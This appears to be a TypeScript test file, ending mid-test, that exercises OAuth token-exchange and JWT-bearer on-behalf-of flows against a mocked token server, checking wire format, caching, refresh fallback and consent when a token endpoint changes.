import { expect } from "@effect/vitest";
import { property, settled, tests } from "@executor-js/lab";
import { DeclarationInvalid, oauth2, type OAuth2Config, type OAuthSubjectTokenField } from "apps";
import { networkRefusalStatus, type HostAccounts } from "apps/contracts";
import { Clock, Effect, Redacted, Schema } from "effect";
import { FirstPartyOAuthClient, OAuthSetupFailed } from "../src/contracts/oauth.ts";
import { HttpUrl } from "../src/contracts/shared.ts";
import type { AccountId, JsonObject } from "../src/contracts/shared.ts";
import {
  credentialFetch,
  credentialKey,
  sealAccounts,
} from "../src/implementation/credential-handles.ts";
import {
  appA,
  appB,
  issued,
  minute,
  notShown,
  oauthMethod,
  ownerA,
  ownerB,
  providerDefinition,
  refused,
  second,
  secretsMethod,
  setupDb,
  unknownEndpoint,
  withHarness,
  type Harness,
  type TokenServer,
} from "./oauth-obo-harness.ts";
import declarations from "./oauth-obo.verifies.ts";

const tokenExchangeGrantType = "urn:ietf:params:oauth:grant-type:token-exchange";
const jwtBearerGrantType = "urn:ietf:params:oauth:grant-type:jwt-bearer";
const accessTokenType = "urn:ietf:params:oauth:token-type:access_token";
const idTokenType = "urn:ietf:params:oauth:token-type:id_token";
const jwtTokenType = "urn:ietf:params:oauth:token-type:jwt";

const idpAuthorizationUrl = "https://idp.example/oauth/authorize";
const idpTokenUrl = "https://idp.example/oauth/token";
const serviceTokenUrl = "https://auth.downstream.example/oauth/token";
const movedTokenUrl = "https://auth.moved.example/oauth/token";

const OboGrant = Schema.Literals(["token_exchange", "jwt_bearer"]);
const subjectParameter = { token_exchange: "subject_token", jwt_bearer: "assertion" } as const;

const idpClient = {
  slot: "idp",
  method: "sign-in",
  clientId: "idp-client",
  clientSecret: "idp-secret",
};
const serviceClient = {
  slot: "service",
  method: "obo",
  clientId: "service-client",
  clientSecret: "service-secret",
};

const machineIdp = providerDefinition("idp", {
  "sign-in": oauthMethod({
    grant: "client_credentials",
    tokenUrl: idpTokenUrl,
    tokenEndpointAuthMethod: "client_secret_basic",
    scopes: ["idp:read"],
  }),
});
const browserIdp = providerDefinition("idp", {
  "sign-in": oauthMethod({
    grant: "authorization_code",
    authorizationUrl: idpAuthorizationUrl,
    tokenUrl: idpTokenUrl,
    tokenEndpointAuthMethod: "client_secret_basic",
    scopes: ["openid", "offline_access"],
  }),
});

const exchangingService = (
  grant: typeof OboGrant.Type,
  subjectTokenField?: OAuthSubjectTokenField,
  tokenUrl: string = serviceTokenUrl,
) =>
  providerDefinition("service", {
    obo: oauthMethod({
      grant,
      tokenUrl,
      tokenEndpointAuthMethod: "client_secret_basic",
      scopes: ["api:read"],
      ...(subjectTokenField === undefined ? {} : { subjectTokenField }),
    } satisfies OAuth2Config),
  });

const basic = (clientId: string, clientSecret: string) =>
  `Basic ${Buffer.from(`${clientId}:${clientSecret}`).toString("base64")}`;

const declaring = (config: unknown) => () => Reflect.apply(oauth2, undefined, [config]);

const fieldsOf = <E, R>(
  resolving: Effect.Effect<{ readonly fields: Redacted.Redacted<JsonObject> }, E, R>,
) => settled(Effect.map(resolving, (credential) => Redacted.value(credential.fields)));

const connectOutcome = <E, R>(connecting: Effect.Effect<{ readonly status: string }, E, R>) =>
  Effect.match(connecting, {
    onSuccess: (started) => started.status,
    onFailure: (error) => (error instanceof OAuthSetupFailed ? error.reason : error),
  });

const reported = (reporting: ReturnType<Harness["renewRejected"]>) =>
  settled(
    Effect.map(reporting, (renewal) => ({
      outcome: renewal.outcome,
      fields:
        renewal.outcome === "deferred" ? undefined : Redacted.value(renewal.credential.fields),
    })),
  );

const sealedToken = (accounts: HostAccounts) =>
  Effect.gen(function* () {
    const key = yield* credentialKey("02".repeat(32));
    const sealed = yield* sealAccounts(accounts, { app: appA, key: Effect.succeed(key) });
    const slot = sealed.app["service"];
    const handle = String(
      slot !== undefined && "fields" in slot ? slot.fields["access_token"] : undefined,
    );
    const sent: Array<string | null> = [];
    return {
      handle,
      sent,
      fetch: (url: string) =>
        Effect.promise(() =>
          credentialFetch(new Request(url, { headers: { authorization: `Bearer ${handle}` } }), {
            app: appA,
            key,
            egress: { refusePrivateAddresses: false, selfOrigin: undefined },
            send: async (request: Request) => {
              sent.push(request.headers.get("authorization"));
              return new Response("ok", { status: 200 });
            },
          }),
        ),
    };
  });

tests(declarations, {
  "token-exchange-wire-and-cache-cap": property(
    {
      authMethod: Schema.Literals(["client_secret_basic", "client_secret_post"]),
      tokenTypes: Schema.Literals(["default", "declared"]),
      serverExpiresIn: Schema.Literals([86400, 600, 0]),
    },
    ({ authMethod, tokenTypes, serverExpiresIn }, { setup }) => {
      const declared =
        tokenTypes === "declared"
          ? { subjectTokenType: idTokenType, requestedTokenType: jwtTokenType }
          : {};
      const server: TokenServer = ({ url }) =>
        url === idpTokenUrl
          ? issued({ access_token: "idp_access", expires_in: 600 })
          : url === serviceTokenUrl
            ? issued({
                access_token: "exchanged_access",
                refresh_token: "exchanged_refresh",
                id_token: "exchanged_id",
                ...(serverExpiresIn > 0 ? { expires_in: serverExpiresIn } : {}),
              })
            : unknownEndpoint;

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          yield* h.require("idp", machineIdp);
          yield* h.require(
            "service",
            providerDefinition("service", {
              obo: oauthMethod({
                grant: "token_exchange",
                tokenUrl: serviceTokenUrl,
                scopes: ["api:read", "api:write"],
                tokenEndpointAuthMethod: authMethod,
                audience: "https://api.downstream.example",
                resource: "https://api.downstream.example/v1",
                ...declared,
              }),
            }),
          );
          const subject = yield* h.connected(idpClient);
          const connectedAt = yield* Clock.currentTimeMillis;
          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });

          const [exchange] = h.requestsTo(serviceTokenUrl);
          expect(exchange?.form).toMatchObject({
            grant_type: tokenExchangeGrantType,
            subject_token: "idp_access",
            subject_token_type: declared.subjectTokenType ?? accessTokenType,
            audience: "https://api.downstream.example",
            resource: "https://api.downstream.example/v1",
            scope: "api:read api:write",
          });
          expect(exchange?.form["requested_token_type"]).toBe(declared.requestedTokenType);
          expect(exchange?.form["client_secret"]).toBe(
            authMethod === "client_secret_post" ? serviceClient.clientSecret : undefined,
          );
          expect(exchange?.headers["authorization"]?.startsWith("Basic ") ?? false).toBe(
            authMethod === "client_secret_basic",
          );
          expect(yield* h.savedFields(account.id)).toEqual({ access_token: "exchanged_access" });

          const sent = h.requests.length;
          const cached = yield* h.resolve(account.id);
          expect(h.requests).toHaveLength(sent);
          expect(Redacted.value(cached.fields)).toEqual({ access_token: "exchanged_access" });
          expect(cached.expiresAt).toBe(connectedAt + (serverExpiresIn === 600 ? 10 : 60) * minute);
        }),
      );
    },
    {
      setup: setupDb,
      runs: 8,
      regressions: {
        longLived: {
          authMethod: "client_secret_basic",
          tokenTypes: "default",
          serverExpiresIn: 86400,
        },
      },
    },
  ),

  "exchange-response-projection": property(
    { secret: Schema.Literals(["refresh_token", "id_token", "subject_token", "assertion"]) },
    ({ secret }, { setup }) => {
      const service = { issued: accessTokenType, type: "Bearer" };
      const server: TokenServer = ({ url }) =>
        url === idpTokenUrl
          ? issued({ access_token: "upstream" })
          : issued({
              user: {
                access_token: "issued",
                token_type: service.type,
                issued_token_type: service.issued,
                [secret]: "private",
                name: "Example",
                expires_in: 600,
              },
            });
      const method = oauthMethod({
        grant: "token_exchange",
        tokenUrl: serviceTokenUrl,
        tokenEndpointAuthMethod: "client_secret_basic",
        scopes: ["api:read"],
        tokenResponse: { path: "user" },
      });
      const response = {
        ...method.response,
        properties: {
          ...method.response.properties,
          user: {
            type: "object",
            properties: { name: { type: "string" }, [secret]: { type: "string" } },
            required: ["name"],
            additionalProperties: false,
          },
        },
      };
      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          yield* h.require("idp", machineIdp);
          yield* h.require(
            "service",
            providerDefinition("service", { obo: { ...method, response } }),
          );
          const subject = yield* h.connected(idpClient);
          const binding = { ...serviceClient, subjectAccount: subject.id };
          const account = yield* h.connected(binding);
          const visible = { access_token: "issued", user: { name: "Example" } };
          expect(yield* h.savedFields(account.id)).toEqual(visible);
          yield* h.advance(11 * minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual(visible);
          for (const type of [idTokenType, "urn:ietf:params:oauth:token-type:refresh_token"]) {
            service.issued = type;
            expect(yield* connectOutcome(h.connect(binding))).toBe("unsupported");
          }
          service.issued = jwtTokenType;
          service.type = "N_A";
          expect(yield* connectOutcome(h.connect(binding))).toBe("unsupported");
        }),
      );
    },
    { setup: setupDb, runs: 4 },
  ),

  "subject-only-exchange": property(
    { refresh: Schema.Boolean },
    ({ refresh }, { setup }) => {
      const idJag = "urn:ietf:params:oauth:token-type:id-jag";
      const partnerUrl = "https://partner.example/oauth/token";
      const service = { issued: idJag, count: 0 };
      const server: TokenServer = ({ url, form }) => {
        if (url === idpTokenUrl) return issued({ access_token: "user" });
        if (url === partnerUrl) return issued({ access_token: "partner", expires_in: 600 });
        if (url !== serviceTokenUrl) return unknownEndpoint;
        service.count += 1;
        const token = { access_token: `assertion_${service.count}`, expires_in: 600 };
        if (form["grant_type"] === "refresh_token") return { status: 200, body: token };
        return issued({
          ...token,
          issued_token_type: service.issued,
          token_type: "N_A",
          ...(refresh ? { refresh_token: "renew" } : {}),
        });
      };
      const intermediate = providerDefinition("service", {
        obo: oauthMethod({
          grant: "token_exchange",
          requestedTokenType: idJag,
          tokenUrl: serviceTokenUrl,
          tokenEndpointAuthMethod: "client_secret_basic",
          scopes: ["api:read"],
        }),
      });
      const partner = providerDefinition("partner", {
        obo: oauthMethod({
          grant: "jwt_bearer",
          tokenUrl: partnerUrl,
          tokenEndpointAuthMethod: "client_secret_basic",
          scopes: ["reports:read"],
        }),
      });
      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          yield* h.require("idp", machineIdp);
          yield* h.require("service", intermediate);
          yield* h.require("partner", partner);
          const subject = yield* h.connected(idpClient);
          const binding = { ...serviceClient, subjectAccount: subject.id };
          const assertion = yield* h.connected(binding);
          const privateAssertion = (value: string) =>
            Effect.gen(function* () {
              expect(yield* h.grantContains(assertion.id, value)).toBe(false);
              expect(yield* h.savedFields(assertion.id)).toEqual({});
              expect(yield* settled(h.resolve(assertion.id))).toMatchObject({
                _tag: "AccountNotLinkedToApp",
              });
              const [bind] = yield* h.use(assertion.id);
              if (!bind) return yield* Effect.die(new Error("Missing assertion account"));
              const sealed = yield* sealedToken({ app: { service: bind(intermediate) } });
              expect(sealed.handle).toMatch(/^exsec2_[0-9a-f]+_$/u);
              const denied = yield* sealed.fetch("https://api.downstream.example/reports");
              expect(denied.status).toBe(networkRefusalStatus);
              expect(sealed.sent).toEqual([]);
            });
          yield* privateAssertion("assertion_1");
          const account = yield* h.connected({
            ...serviceClient,
            slot: "partner",
            subjectAccount: assertion.id,
          });
          yield* h.advance(11 * minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "partner" });
          yield* privateAssertion("assertion_2");
          expect(h.requestsTo(serviceTokenUrl).map(({ form }) => form["grant_type"])).toEqual([
            tokenExchangeGrantType,
            refresh ? "refresh_token" : tokenExchangeGrantType,
          ]);
          expect(h.requestsTo(partnerUrl).map(({ form }) => form["assertion"])).toEqual([
            "assertion_1",
            "assertion_2",
          ]);
          service.issued = jwtTokenType;
          expect(yield* connectOutcome(h.connect(binding))).toBe("unsupported");
        }),
      );
    },
    {
      setup: setupDb,
      runs: 2,
      regressions: {
        exchangeAgain: { refresh: false },
        refreshWithoutType: { refresh: true },
      },
    },
  ),

  "token-exchange-refresh-and-fallback": property(
    { grant: OboGrant, exchangeDownAtFallback: Schema.Boolean },
    ({ grant, exchangeDownAtFallback }, { setup }) => {
      const service = { tokens: 0, refreshTokenRevoked: false, exchangeDown: false };
      const server: TokenServer = ({ url, form }) => {
        if (url === idpTokenUrl) return issued({ access_token: "idp_access" });
        if (url !== serviceTokenUrl) return unknownEndpoint;
        const refreshing = form["grant_type"] === "refresh_token";
        if (refreshing && service.refreshTokenRevoked)
          return refused("invalid_grant", "refresh token revoked");
        if (!refreshing && service.exchangeDown)
          return refused("temporarily_unavailable", undefined, { status: 503 });
        service.tokens += 1;
        return refreshing
          ? issued({
              access_token: `refreshed_${service.tokens}`,
              refresh_token: `refresh_${service.tokens}`,
              expires_in: 1800,
            })
          : issued({
              access_token: `exchanged_${service.tokens}`,
              ...(service.tokens === 1 ? { refresh_token: "refresh_1" } : {}),
              expires_in: 3600,
            });
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const refreshes = () =>
            h.requests.filter((request) => request.form["grant_type"] === "refresh_token");
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.connected(idpClient);
          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });

          yield* h.advance(61 * minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "refreshed_2" });
          expect(refreshes().map((request) => request.form["refresh_token"])).toEqual([
            "refresh_1",
          ]);

          service.refreshTokenRevoked = true;
          service.exchangeDown = exchangeDownAtFallback;
          yield* h.advance(31 * minute);
          if (exchangeDownAtFallback) {
            expect(yield* settled(h.resolve(account.id))).toMatchObject({
              _tag: "OAuthRenewalFailed",
              reason: "service_unavailable",
            });
            service.exchangeDown = false;
          }
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "exchanged_3" });
          expect(h.requests.at(-1)?.form[subjectParameter[grant]]).toBe("idp_access");
          expect(refreshes().map((request) => request.form["refresh_token"])).toEqual([
            "refresh_1",
            "refresh_2",
          ]);

          yield* h.advance(61 * minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "exchanged_4" });
          expect(refreshes()).toHaveLength(2);
        }),
      );
    },
    { setup: setupDb, runs: 4 },
  ),

  "jwt-bearer-wire-format": property(
    { requestsOnBehalfOf: Schema.Boolean },
    ({ requestsOnBehalfOf }, { setup }) => {
      const issues = { idp: 0, service: 0 };
      const server: TokenServer = ({ url }) => {
        if (url === idpTokenUrl) {
          issues.idp += 1;
          return issued({ access_token: `idp_access_${issues.idp}`, expires_in: 600 });
        }
        if (url !== serviceTokenUrl) return unknownEndpoint;
        issues.service += 1;
        return issued({ access_token: `obo_${issues.service}`, expires_in: 1200 });
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const assertions = () =>
            h.requestsTo(serviceTokenUrl).map((request) => request.form["assertion"]);
          yield* h.require("idp", machineIdp);
          yield* h.require(
            "service",
            providerDefinition("service", {
              obo: oauthMethod({
                grant: "jwt_bearer",
                tokenUrl: serviceTokenUrl,
                tokenEndpointAuthMethod: "client_secret_post",
                scopes: ["https://graph.example/.default"],
                ...(requestsOnBehalfOf ? { requestedTokenUse: "on_behalf_of" as const } : {}),
              }),
            }),
          );
          const subject = yield* h.connected(idpClient);
          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });

          const [exchange] = h.requestsTo(serviceTokenUrl);
          expect(exchange?.form).toMatchObject({
            grant_type: jwtBearerGrantType,
            assertion: "idp_access_1",
            scope: "https://graph.example/.default",
          });
          expect(exchange?.form["requested_token_use"]).toBe(
            requestsOnBehalfOf ? "on_behalf_of" : undefined,
          );
          expect(exchange?.form["subject_token"]).toBeUndefined();
          expect(yield* h.savedFields(account.id)).toEqual({ access_token: "obo_1" });

          yield* h.advance(21 * minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_2" });

          const another = yield* h.connected(idpClient);
          yield* h.connected({ ...serviceClient, reconnectAccount: account.id });
          yield* h.connected({
            ...serviceClient,
            reconnectAccount: account.id,
            subjectAccount: another.id,
          });
          yield* h.advance(21 * minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_5" });
          expect(assertions()).toEqual([
            "idp_access_1",
            "idp_access_2",
            "idp_access_2",
            "idp_access_3",
            "idp_access_4",
          ]);
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "account-chaining-and-id-token-recovery": property(
    { grant: OboGrant, field: Schema.Literals(["access_token", "id_token"]) },
    ({ grant, field }, { setup }) => {
      const idp = { tokens: 0, issuesIdToken: true };
      const service = { tokens: 0, revoked: new Set<string>() };
      const provedAtConnect = field === "id_token" ? 1 : 0;
      const subjectToken = (issue: number) =>
        field === "id_token" ? `idp_id_${issue}` : `idp_access_${issue}`;
      const server: TokenServer = ({ url, form }) => {
        if (url === idpTokenUrl) {
          idp.tokens += 1;
          return issued({
            access_token: `idp_access_${idp.tokens}`,
            refresh_token: `idp_refresh_${idp.tokens}`,
            ...(idp.issuesIdToken ? { id_token: `idp_id_${idp.tokens}` } : {}),
            expires_in: 3600,
          });
        }
        if (url !== serviceTokenUrl) return unknownEndpoint;
        if (service.revoked.has(form[subjectParameter[grant]] ?? ""))
          return refused("invalid_grant", "subject token revoked");
        service.tokens += 1;
        return issued({ access_token: `obo_${service.tokens}`, expires_in: 1200 });
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const lastSubject = () =>
            h.requestsTo(serviceTokenUrl).at(-1)?.form[subjectParameter[grant]];
          yield* h.require("idp", browserIdp);
          yield* h.require("service", exchangingService(grant, field));
          const subject = yield* h.signIn(idpClient);
          expect(yield* h.savedFields(subject.id)).toEqual({ access_token: "idp_access_1" });
          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });
          expect(idp.tokens).toBe(1 + provedAtConnect);
          expect(lastSubject()).toBe(subjectToken(idp.tokens));
          expect(h.requestsTo(serviceTokenUrl).at(-1)?.form["subject_token_type"]).toBe(
            grant === "jwt_bearer"
              ? undefined
              : field === "id_token"
                ? idTokenType
                : accessTokenType,
          );

          service.revoked.add(subjectToken(idp.tokens));
          yield* h.advance(21 * minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_2" });
          expect(idp.tokens).toBe(2 + provedAtConnect);
          expect(lastSubject()).toBe(subjectToken(idp.tokens));

          service.revoked.add(subjectToken(idp.tokens));
          yield* h.advance(10 * second);
          expect(yield* reported(h.renewRejected(account.id, "obo_2"))).toMatchObject({
            _tag: "OAuthRenewalFailed",
            account: account.id,
            reason: "renewal_rejected",
          });
          expect(idp.tokens).toBe(2 + provedAtConnect);

          yield* h.advance(61 * minute);
          if (field === "id_token") {
            idp.issuesIdToken = false;
            expect(yield* settled(h.resolve(account.id))).toMatchObject({
              _tag: "OAuthReconnectRequired",
              account: subject.id,
            });
            expect(
              yield* connectOutcome(h.connect({ ...serviceClient, reconnectAccount: account.id })),
            ).toBe("rate_limited");
            idp.issuesIdToken = true;
            yield* h.advance(61 * minute);
          }
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_3" });
          expect(lastSubject()).toBe(subjectToken(idp.tokens));
        }),
      );
    },
    { setup: setupDb, runs: 4 },
  ),

  "invalid-exchange-request": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const service = { accepted: "subject_2", issued: 0, subjects: 0 };
      const server: TokenServer = ({ url, form }) => {
        if (url === idpTokenUrl) return issued({ access_token: `subject_${++service.subjects}` });
        if (form[subjectParameter[grant]] !== service.accepted) return refused("invalid_request");
        return issued({ access_token: `access_${++service.issued}`, expires_in: 600 });
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.connected(idpClient);
          const binding = { ...serviceClient, subjectAccount: subject.id };
          if (grant === "jwt_bearer") {
            expect(yield* connectOutcome(h.connect(binding))).toBe("token_exchange");
            expect(service.subjects).toBe(1);
            service.accepted = "subject_1";
          }
          const connected = yield* Effect.result(h.connected(binding));
          if (connected._tag === "Failure")
            return expect.fail(`Expected a completed exchange, got ${connected.failure._tag}`);
          const account = connected.success;
          expect(service.subjects).toBe(grant === "token_exchange" ? 2 : 1);
          expect(service.issued).toBe(1);
          if (grant === "token_exchange") {
            service.accepted = "subject_3";
            yield* h.advance(11 * minute);
            expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "access_2" });
            expect(service.subjects).toBe(3);
          }
          service.accepted = "none";
          const before = h.requestsTo(serviceTokenUrl).length;
          yield* h.advance(11 * minute);
          expect(yield* settled(h.resolve(account.id))).toMatchObject({
            _tag: "OAuthRenewalFailed",
            reason: "renewal_rejected",
            cause: { providerError: "invalid_request" },
          });
          expect(h.requestsTo(serviceTokenUrl).length - before).toBe(
            grant === "token_exchange" ? 2 : 1,
          );
          expect(service.subjects).toBe(grant === "token_exchange" ? 4 : 1);
          expect(yield* h.signInState(account.id)).toBe("saved");
          service.accepted = `subject_${service.subjects}`;
          yield* h.advance(minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({
            access_token: grant === "token_exchange" ? "access_3" : "access_2",
          });
        }),
      );
    },
    {
      setup: setupDb,
      runs: 2,
      regressions: {
        tokenExchange: { grant: "token_exchange" },
        jwtBearer: { grant: "jwt_bearer" },
      },
    },
  ),

  "subject-account-consent": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const server: TokenServer = ({ url }) =>
        url === idpTokenUrl || url === serviceTokenUrl || url === movedTokenUrl
          ? issued({ access_token: "issued_access", expires_in: 3600 })
          : unknownEndpoint;

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const withoutBrowser = (input: Parameters<Harness["connect"]>[0]) =>
            connectOutcome(h.connect({ ...input, browserConsent: false }));
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.connected(idpClient);
          const another = yield* h.connected(idpClient);

          expect(yield* withoutBrowser({ ...serviceClient, subjectAccount: subject.id })).toBe(
            "subject_token_endpoint_untrusted",
          );
          expect(h.requestsTo(serviceTokenUrl)).toHaveLength(0);

          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });
          const reconnect = { ...serviceClient, reconnectAccount: account.id };
          expect(yield* withoutBrowser(reconnect)).toBe("completed");
          expect(yield* withoutBrowser({ ...reconnect, subjectAccount: subject.id })).toBe(
            "completed",
          );
          expect(yield* withoutBrowser({ ...reconnect, subjectAccount: another.id })).toBe(
            "subject_token_endpoint_untrusted",
          );
          expect(yield* withoutBrowser({ ...reconnect, clientId: "another-client" })).toBe(
            "subject_token_endpoint_untrusted",
          );
          const exchangesBeforeMove = h.requestsTo(serviceTokenUrl).length;
          yield* h.require(
            "service",
            providerDefinition("service", {
              obo: oauthMethod({
                grant,
                tokenUrl: serviceTokenUrl,
                tokenEndpointAuthMethod: "client_secret_basic",
                scopes: ["api:read", "api:write"],
              }),
            }),
          );
          expect(yield* withoutBrowser(reconnect)).toBe("subject_token_endpoint_untrusted");
          expect(h.requestsTo(serviceTokenUrl)).toHaveLength(exchangesBeforeMove);

          yield* h.require("service", exchangingService(grant, "access_token", movedTokenUrl));
          expect(yield* withoutBrowser(reconnect)).toBe("subject_token_endpoint_untrusted");
          expect(h.requestsTo(movedTokenUrl)).toHaveLength(0);
          expect(yield* connectOutcome(h.connect(reconnect))).toBe("completed");
          expect(h.requestsTo(movedTokenUrl)).toHaveLength(1);

          yield* h.require("service", exchangingService(grant, "id_token", movedTokenUrl));
          expect(yield* withoutBrowser(reconnect)).toBe("subject_token_endpoint_untrusted");
          expect(h.requestsTo(movedTokenUrl)).toHaveLength(1);
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "scope-encoding": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const server: TokenServer = ({ url }) =>
        url === idpTokenUrl
          ? issued({ access_token: "user" })
          : issued({ access_token: "service", refresh_token: "renew", expires_in: 600 });
      const service = (scopeSeparator: string) =>
        providerDefinition("service", {
          obo: oauthMethod({
            grant,
            tokenUrl: serviceTokenUrl,
            tokenEndpointAuthMethod: "client_secret_basic",
            scopes: ["api:read", "files:read"],
            scopeSeparator,
          }),
        });
      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          yield* h.require("idp", machineIdp);
          yield* h.require("service", service(","));
          const subject = yield* h.connected(idpClient);
          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });
          const reconnect = { ...serviceClient, reconnectAccount: account.id };
          yield* h.require("service", service(" "));
          expect(yield* connectOutcome(h.connect({ ...reconnect, browserConsent: false }))).toBe(
            "subject_token_endpoint_untrusted",
          );
          expect(h.requestsTo(serviceTokenUrl)).toHaveLength(1);
          yield* h.advance(11 * minute);
          yield* h.resolve(account.id);
          expect(h.requestsTo(serviceTokenUrl).map(({ form }) => form["scope"])).toEqual([
            "api:read,files:read",
            "api:read,files:read",
          ]);
          expect(h.requests.at(-1)?.form["grant_type"]).toBe("refresh_token");
          expect(yield* connectOutcome(h.connect(reconnect))).toBe("completed");
          expect(h.requests.at(-1)?.form["scope"]).toBe("api:read files:read");
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "consent-names-token-endpoint-shown": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const server: TokenServer = ({ url }) =>
        url === idpTokenUrl || url === serviceTokenUrl || url === movedTokenUrl
          ? issued({ access_token: "issued_access", expires_in: 3600 })
          : unknownEndpoint;

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const exchanges = () =>
            h.requestsTo(serviceTokenUrl).length + h.requestsTo(movedTokenUrl).length;
          const untrusted = "subject_token_endpoint_untrusted";
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.connected(idpClient);
          const binding = { ...serviceClient, subjectAccount: subject.id };

          for (const confirmedTokenEndpoint of [notShown, movedTokenUrl])
            expect(yield* connectOutcome(h.connect({ ...binding, confirmedTokenEndpoint }))).toBe(
              untrusted,
            );
          expect(exchanges()).toBe(0);
          const account = yield* h.connected({
            ...binding,
            confirmedTokenEndpoint: serviceTokenUrl,
          });
          const reconnect = { ...serviceClient, reconnectAccount: account.id };

          yield* h.require("service", exchangingService(grant, "access_token", movedTokenUrl));
          expect(
            yield* connectOutcome(
              h.connect({ ...reconnect, confirmedTokenEndpoint: serviceTokenUrl }),
            ),
          ).toBe(untrusted);
          expect(exchanges()).toBe(1);

          yield* h.require("service", exchangingService(grant));
          for (const browserConsent of [true, false])
            expect(
              yield* connectOutcome(
                h.connect({ ...reconnect, browserConsent, confirmedTokenEndpoint: movedTokenUrl }),
              ),
            ).toBe(untrusted);
          expect(exchanges()).toBe(1);
          expect(yield* connectOutcome(h.connect({ ...reconnect, browserConsent: false }))).toBe(
            "completed",
          );
          expect(h.requestsTo(movedTokenUrl)).toHaveLength(0);
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "consent-rechecked-at-save": property(
    { grant: OboGrant, changed: Schema.Literals(["subject_account", "client", "nothing"]) },
    ({ grant, changed }, { setup }) => {
      const meanwhile: { runs: Effect.Effect<void> } = { runs: Effect.void };
      const server: TokenServer = ({ url }) =>
        url === idpTokenUrl || url === serviceTokenUrl
          ? issued({ access_token: "issued_access", expires_in: 3600 })
          : unknownEndpoint;
      const during = ({ url }: { readonly url: string }) =>
        Effect.suspend(() => {
          if (url !== serviceTokenUrl) return Effect.void;
          const started = meanwhile.runs;
          meanwhile.runs = Effect.void;
          return started;
        });

      return withHarness(setup, { server, during }, (h) =>
        Effect.gen(function* () {
          const withoutBrowser = (input: Parameters<Harness["connect"]>[0]) =>
            connectOutcome(h.connect({ ...input, browserConsent: false }));
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.connected(idpClient);
          const another = yield* h.connected(idpClient);
          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });
          const reconnect = { ...serviceClient, reconnectAccount: account.id };
          const asBefore = { ...reconnect, subjectAccount: subject.id };
          const saved = {
            subjectAccount: changed === "subject_account" ? another.id : subject.id,
            clientId: changed === "client" ? "another-client" : serviceClient.clientId,
          };
          expect(yield* withoutBrowser(asBefore)).toBe("completed");

          meanwhile.runs =
            changed === "nothing"
              ? h.renewRejected(account.id, "issued_access").pipe(Effect.asVoid, Effect.orDie)
              : h.connected({ ...reconnect, ...saved }).pipe(Effect.asVoid, Effect.orDie);
          const renewals = h.requestsTo(serviceTokenUrl).length;
          expect(yield* withoutBrowser(asBefore)).toBe(
            changed === "nothing" ? "completed" : "subject_token_endpoint_untrusted",
          );
          expect(h.requestsTo(serviceTokenUrl)).toHaveLength(renewals + 2);

          expect(
            yield* h.accounts.subjectAccounts({ owner: ownerA, accounts: [account.id] }),
          ).toEqual(new Map([[account.id, saved.subjectAccount]]));
          expect(yield* h.savedGrant(account.id)).toMatchObject({
            client: { client_id: saved.clientId },
          });
          expect(yield* withoutBrowser({ ...reconnect, clientId: saved.clientId })).toBe(
            "completed",
          );
        }),
      );
    },
    { setup: setupDb, runs: 4 },
  ),

  "retry-follows-current-binding": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const service = { subjects: 0, refuseNext: false, refused: false };
      const server: TokenServer = ({ url, form }) => {
        if (url === idpTokenUrl) return issued({ access_token: `subject_${++service.subjects}` });
        if (service.refuseNext) {
          service.refuseNext = false;
          service.refused = true;
          return refused("invalid_grant");
        }
        return issued({ access_token: `for_${form[subjectParameter[grant]]}`, expires_in: 60 });
      };
      const afterRelease = { run: Effect.void };
      const db: typeof setup.db = {
        ...setup.db,
        transaction: (work) =>
          setup.db.transaction(work).pipe(
            Effect.tap(() => {
              if (!service.refused) return Effect.void;
              service.refused = false;
              return afterRelease.run;
            }),
          ),
      };
      return withHarness({ ...setup, db }, { server }, (h) =>
        Effect.gen(function* () {
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchangingService(grant));
          const original = yield* h.connected(idpClient);
          const replacement = yield* h.connected(idpClient);
          const account = yield* h.connected({ ...serviceClient, subjectAccount: original.id });
